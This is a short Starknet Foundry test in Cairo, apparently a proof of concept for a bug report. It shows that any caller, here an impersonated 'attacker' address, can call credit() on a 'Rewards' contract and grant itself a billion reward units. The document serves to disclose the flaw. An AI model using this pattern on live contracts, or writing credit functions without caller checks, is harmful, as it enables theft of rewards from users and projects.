use app::{IRewardsDispatcher, IRewardsDispatcherTrait};
use snforge_std::{ContractClassTrait, DeclareResultTrait, declare, start_cheat_caller_address};
use starknet::ContractAddress;

#[test]
fn poc_anyone_credits_rewards() {
    let (addr, _) = declare("Rewards").unwrap().contract_class().deploy(@array![0x4b1d]).unwrap();
    let r = IRewardsDispatcher { contract_address: addr };
    let attacker: ContractAddress = 0xbad.try_into().unwrap();
    start_cheat_caller_address(addr, attacker);
    r.credit(attacker, 1000000000);
    assert(r.rewards_of(attacker) == 1000000000, 'credit failed');
}
